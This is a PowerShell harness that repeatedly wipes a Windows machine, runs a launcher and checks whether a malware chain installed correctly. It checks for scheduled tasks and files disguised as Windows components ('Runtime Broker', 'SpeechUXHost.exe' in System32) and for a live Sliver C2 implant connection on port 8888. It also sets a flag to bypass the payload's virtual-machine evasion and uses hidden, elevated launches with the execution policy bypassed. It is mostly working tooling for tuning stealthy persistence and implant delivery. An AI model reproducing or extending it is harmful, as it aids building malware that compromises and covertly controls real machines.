# run_n_times.ps1 - wipe, install, verify, repeat. Prints one row per run.
#
#   powershell -File tools\run_n_times.ps1 -Runs 6
param([int]$Runs = 6)

$results = @()
for ($i = 1; $i -le $Runs; $i++) {
    # clean slate
    $w = Start-Process powershell -ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-File',
        (Join-Path $PSScriptRoot 'wipe_chain.ps1') -Verb RunAs -PassThru -WindowStyle Hidden
    $w | Wait-Process -Timeout 120

    # VM skip flag (this PC runs VMware tooling)
    $f = Start-Process powershell -ArgumentList '-NoProfile','-Command',
        'New-Item -ItemType File -Force C:\Windows\rbh.flag | Out-Null' -Verb RunAs -PassThru -WindowStyle Hidden
    $f | Wait-Process -Timeout 60

    # launch with the current token
    $start = (Get-Date).ToUniversalTime().ToString('yyyy-MM-dd HH:mm:ss')
    & (Join-Path $PSScriptRoot 'rbh-run.ps1') -WorkDir (Join-Path $env:TEMP "rbh-run") | Out-Null

    $tasks = $false
    $files = $false
    $sliver = $false
    $triggered = $false
    for ($t = 0; $t -lt 30; $t++) {
        Start-Sleep -Seconds 3
        if (-not $tasks) {
            $tasks = @(Get-ScheduledTask -TaskName 'Runtime Broker', 'Microsoft Speech UX' -ErrorAction SilentlyContinue).Count -eq 2
        }
        if (-not $files) {
            $files = @(Get-ChildItem 'C:\Windows\System32\RuntimeBrokerHost.*', 'C:\Windows\SysWOW64\SpeechUXHost.exe' -ErrorAction SilentlyContinue).Count -eq 3
        }
        if ($tasks -and $files -and -not $triggered) {
            Start-ScheduledTask -TaskName 'Microsoft Speech UX' -ErrorAction SilentlyContinue
            $triggered = $true
        }
        if (-not $sliver) {
            # an established implant connection on the sliver C2 port; the
            # session log line only appears on the first check-in of an implant
            $open = [int](wsl -d Ubuntu -u root -- bash -lc "ss -tn state established | grep -c ':8888 '")
            $sliver = $open -gt 0
        }
        if ($tasks -and $files -and $sliver) { break }
    }
    $results += [pscustomobject]@{ Run = $i; Tasks = $tasks; Files = $files; Sliver = $sliver }
    "{0}: tasks={1} files={2} sliver={3}" -f $i, $tasks, $files, $sliver
}
''
$pass = @($results | Where-Object { $_.Tasks -and $_.Files -and $_.Sliver }).Count
"passed $pass / $Runs"
